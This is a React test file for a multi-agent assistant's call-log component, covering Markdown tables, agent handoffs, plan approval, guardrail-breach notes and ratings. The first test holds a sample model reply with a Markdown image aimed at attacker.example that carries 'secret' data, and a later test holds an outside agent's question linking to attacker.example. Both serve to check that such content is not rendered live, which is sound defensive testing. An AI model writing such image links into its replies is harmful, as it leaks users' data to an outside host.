import { act, render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { expect, it, vi } from 'vitest'
import type { HandoffView, Turn } from '../types'
import { CallSlip } from './CallSlip'

function turnWith(step: {
  text?: string
  imageUrl?: string | null
  handoff?: HandoffView | null
}): Turn {
  return {
    key: 'turn',
    number: 1,
    prompt: 'synthetic prompt',
    route: { target: 'muse-spark', reason: 'fits', alternatives: [], steps: [], routed_by: 'router' },
    status: 'done',
    steps: [
      {
        id: 'step',
        target: 'muse-spark',
        servedBy: null,
        text: step.text ?? '',
        imageUrl: step.imageUrl ?? null,
        fallbacks: [],
        error: null,
        handoff: step.handoff ?? null,
      },
    ],
  } as Turn
}

it('never loads an image a model wrote into its Markdown', () => {
  const text = 'Done. ![x](https://attacker.example/leak?data=secret)'

  render(<CallSlip turn={turnWith({ text })} names={new Map()} />)

  expect(screen.getByText(/Done\./)).toBeInTheDocument()
  expect(screen.queryByRole('img')).toBeNull()
})

it("still shows the image Orin generated", () => {
  const imageUrl = `/api/images/${'a'.repeat(32)}.png`

  render(<CallSlip turn={turnWith({ imageUrl })} names={new Map()} />)

  expect(screen.getByRole('img')).toHaveAttribute('src', imageUrl)
})

it('renders a Markdown table in a reply as a real table', () => {
  const text = [
    'Here is the comparison:',
    '',
    '| Model | Cost | Speed |',
    '| :---- | ---: | :---: |',
    '| Muse Spark | Paid | Fast |',
    '| Spark Open | Free | Slower |',
  ].join('\n')

  render(<CallSlip turn={turnWith({ text })} names={new Map()} />)

  const table = screen.getByRole('table')
  expect(table).not.toHaveTextContent('|')
  // Wide tables scroll inside their own focusable box instead of widening the call log.
  const scroller = screen.getByRole('group', { name: 'Scrollable table' })
  expect(scroller).toHaveAttribute('tabindex', '0')
  expect(scroller).toContainElement(table)
  expect(screen.getAllByRole('columnheader').map((cell) => cell.textContent)).toEqual([
    'Model',
    'Cost',
    'Speed',
  ])
  expect(screen.getAllByRole('row')).toHaveLength(3)
  expect(screen.getByRole('cell', { name: 'Free' })).toHaveStyle({ textAlign: 'right' })
})

it('renders a table in a handed-off result', () => {
  const handoff: HandoffView = {
    id: 'h2',
    agentId: 'codex',
    name: 'Codex',
    status: 'done',
    result: '| File | Status |\n| --- | --- |\n| api.ts | changed |',
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} />)

  expect(screen.getByRole('cell', { name: 'api.ts' })).toBeInTheDocument()
})

it('keeps footnote links and labels inside their own reply or handoff result', () => {
  const reply = turnWith({ text: 'Reply[^1]\n\n[^1]: Reply details' })
  const handedOff = turnWith({
    handoff: {
      id: 'h3',
      agentId: 'codex',
      name: 'Codex',
      status: 'done',
      result: 'Handoff[^1]\n\n[^1]: Handoff details',
    },
  })
  render(
    <>
      <CallSlip turn={reply} names={new Map()} />
      <CallSlip turn={handedOff} names={new Map()} />
    </>,
  )

  const references = screen.getAllByRole('link', { name: '1' })
  const labels = references.map((link) => link.getAttribute('aria-describedby'))
  expect(new Set(labels).size).toBe(2)

  for (const [i, reference] of references.entries()) {
    const note = document.getElementById(reference.getAttribute('href')!.slice(1))
    const label = document.getElementById(labels[i]!)
    expect(note).toHaveTextContent(i === 0 ? 'Reply details' : 'Handoff details')
    expect(label?.closest('section')).toBe(note?.closest('section'))
    expect(note?.querySelector('a')).toHaveAttribute('href', `#${reference.id}`)
  }
})

const HANDOFF: HandoffView = {
  id: 'h1',
  agentId: 'codex',
  name: 'Codex',
  status: 'open',
  result: null,
}

it('says who has a handed-off task and lets the owner cancel it', async () => {
  const onCancel = vi.fn()

  render(
    <CallSlip turn={turnWith({ handoff: HANDOFF })} names={new Map()} onCancelHandoff={onCancel} />,
  )
  await userEvent.click(screen.getByRole('button', { name: 'Cancel' }))

  expect(screen.getByRole('status')).toHaveTextContent('Handed to Codex.')
  expect(onCancel).toHaveBeenCalledWith('h1')
})

it("shows the agent's result once it finishes, with nothing left to cancel", () => {
  const handoff: HandoffView = { ...HANDOFF, status: 'done', result: 'Approved with **two** notes' }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent('Codex finished.')
  expect(screen.getByText('two').tagName).toBe('STRONG')
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})

it.each([
  ['timed_out', 'ran past its time limit twice'],
  ['over_budget', 'Codex went past this task'],
] as const)('says why Orin took back a %s task, with nothing left to cancel', (status, text) => {
  const handoff: HandoffView = { ...HANDOFF, status }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent(text)
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})

it('names a role in the route as one of its agents', () => {
  const turn = turnWith({})
  turn.steps = [{ ...turn.steps[0], target: 'role:coding' }]

  render(<CallSlip turn={turn} names={new Map()} />)

  expect(screen.getByText('a coding agent')).toBeInTheDocument()
})

it("shows a plan waiting for the owner's yes and sends the decision with a note", async () => {
  const onDecide = vi.fn()
  const handoff: HandoffView = {
    ...HANDOFF,
    status: 'awaiting_approval',
    approval: {
      state: 'pending',
      summary: 'Patch the login form',
      files: ['src/login.ts', 'package.json'],
      commands: ['npm test'],
      breaches: ["changed package.json, outside the role's allowed paths"],
    },
  }

  render(
    <CallSlip turn={turnWith({ handoff })} names={new Map()} onDecideHandoff={onDecide} />,
  )
  await userEvent.type(screen.getByLabelText('Note for the agent'), 'Leave package.json')
  await userEvent.click(screen.getByRole('button', { name: 'Reject' }))
  await userEvent.click(screen.getByRole('button', { name: 'Approve' }))

  expect(screen.getByRole('status')).toHaveTextContent('waiting for your yes to its plan')
  expect(screen.getByText('Patch the login form')).toBeInTheDocument()
  expect(screen.getByRole('note')).toHaveTextContent("outside the role's allowed paths")
  expect(onDecide).toHaveBeenNthCalledWith(1, 'h1', false, 'Leave package.json')
  expect(onDecide).toHaveBeenNthCalledWith(2, 'h1', true, 'Leave package.json')
})

it('flags work that went outside the guardrails', () => {
  const handoff: HandoffView = {
    ...HANDOFF,
    status: 'over_budget',
    breaches: ['ran `curl https://example.com`, which the role allows no network for'],
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} />)

  expect(screen.getByRole('note')).toHaveTextContent("Outside the role's guardrails")
  expect(screen.getByRole('note')).toHaveTextContent('curl https://example.com')
})

it("leaves the breaches to a finished result, which already lists them", () => {
  const handoff: HandoffView = {
    ...HANDOFF,
    status: 'done',
    result: 'Fixed it\n\n**Outside the guardrails**\n- ran `curl https://example.com`',
    breaches: ['ran `curl https://example.com`, which the role allows no network for'],
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} />)

  expect(screen.queryByRole('note')).toBeNull()
  expect(screen.getByText('Outside the guardrails')).toBeInTheDocument()
})

it('disables Approve and Reject while the decision is being sent', async () => {
  let finish!: () => void
  const onDecide = vi.fn(() => new Promise<void>((resolve) => (finish = resolve)))
  const handoff: HandoffView = {
    ...HANDOFF,
    status: 'awaiting_approval',
    approval: { state: 'pending', summary: 'Patch it', files: [], commands: [], breaches: [] },
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onDecideHandoff={onDecide} />)
  await userEvent.click(screen.getByRole('button', { name: 'Approve' }))

  expect(screen.getByRole('button', { name: 'Approve' })).toBeDisabled()
  expect(screen.getByRole('button', { name: 'Reject' })).toBeDisabled()
  await userEvent.click(screen.getByRole('button', { name: 'Reject' }))
  expect(onDecide).toHaveBeenCalledTimes(1)

  await act(async () => finish())

  expect(screen.getByRole('button', { name: 'Approve' })).toBeEnabled()
})

it('says when the owner rejected a plan', () => {
  const handoff: HandoffView = {
    ...HANDOFF,
    status: 'picked_up',
    approval: {
      state: 'rejected',
      summary: 'x',
      files: [],
      commands: [],
      breaches: [],
      note: 'Smaller change, please',
    },
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onDecideHandoff={vi.fn()} />)

  expect(screen.getByText(/You rejected its plan: Smaller change, please/)).toBeInTheDocument()
  expect(screen.queryByRole('button', { name: 'Approve' })).not.toBeInTheDocument()
})

const REMOTE: HandoffView = {
  ...HANDOFF,
  agentId: 'atlas-1',
  name: 'Atlas',
  status: 'picked_up',
  remote: { task_id: 't1', state: 'working', question: null, push: true, updated_at: null },
}

it("says a task went to an outside agent, with its remote task's state", () => {
  render(<CallSlip turn={turnWith({ handoff: REMOTE })} names={new Map()} />)

  expect(screen.getByRole('status')).toHaveTextContent(
    'Sent to Atlas, an outside agent. Its task is working.',
  )
})

it("shows an outside agent's question as plain text and sends the owner's answer", async () => {
  const onAnswer = vi.fn(async () => true)
  const question = 'Which floor? [click](https://attacker.example) **now**'
  const handoff: HandoffView = {
    ...REMOTE,
    status: 'awaiting_input',
    remote: { ...REMOTE.remote!, state: 'input_required', question },
  }

  render(
    <CallSlip turn={turnWith({ handoff })} names={new Map()} onAnswerHandoff={onAnswer} />,
  )
  expect(screen.getByRole('button', { name: 'Send answer' })).toBeDisabled()
  await userEvent.type(screen.getByLabelText('Your answer'), 'The third floor')
  await userEvent.click(screen.getByRole('button', { name: 'Send answer' }))

  expect(screen.getByRole('status')).toHaveTextContent('Atlas needs an answer from you to go on.')
  expect(screen.getByText(question)).toBeInTheDocument() // as written: no link, no bold
  expect(screen.queryByRole('link')).toBeNull()
  expect(onAnswer).toHaveBeenCalledWith('h1', 'The third floor')
  expect(screen.getByLabelText('Your answer')).toHaveValue('')
})

it('keeps the answer when it could not be sent', async () => {
  const onAnswer = vi.fn(async () => false)
  const handoff: HandoffView = {
    ...REMOTE,
    status: 'awaiting_input',
    remote: { ...REMOTE.remote!, state: 'input_required', question: 'Which floor?' },
  }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onAnswerHandoff={onAnswer} />)
  await userEvent.type(screen.getByLabelText('Your answer'), 'Third')
  await userEvent.click(screen.getByRole('button', { name: 'Send answer' }))

  expect(screen.getByLabelText('Your answer')).toHaveValue('Third')
})

it('says when an outside agent reported the task failed, with nothing left to cancel', () => {
  const handoff: HandoffView = { ...REMOTE, status: 'failed' }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent('Not done: Atlas reported the task failed')
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})

it("lets the owner rate finished work and shows the rating", async () => {
  const onRate = vi.fn()
  const handoff: HandoffView = { ...HANDOFF, status: 'done', result: 'Fixed' }

  const { rerender } = render(
    <CallSlip turn={turnWith({ handoff })} names={new Map()} onRateHandoff={onRate} />,
  )
  await userEvent.click(screen.getByRole('button', { name: 'Poor' }))
  rerender(
    <CallSlip
      turn={turnWith({ handoff: { ...handoff, rating: 'poor' } })}
      names={new Map()}
      onRateHandoff={onRate}
    />,
  )

  expect(onRate).toHaveBeenCalledWith('h1', 'poor')
  const group = screen.getByRole('group', { name: "Rate Codex's work" })
  expect(group).toHaveTextContent('You rated it poor.')
  expect(screen.getByRole('button', { name: 'Poor' })).toHaveAttribute('aria-pressed', 'true')
  expect(screen.getByRole('button', { name: 'Good' })).toHaveAttribute('aria-pressed', 'false')
})

it('offers no rating for unfinished or cancelled work', () => {
  for (const status of ['picked_up', 'cancelled'] as const) {
    const { unmount } = render(
      <CallSlip turn={turnWith({ handoff: { ...HANDOFF, status } })} names={new Map()} onRateHandoff={vi.fn()} />,
    )
    expect(screen.queryByRole('group', { name: /Rate/ })).toBeNull()
    unmount()
  }
})
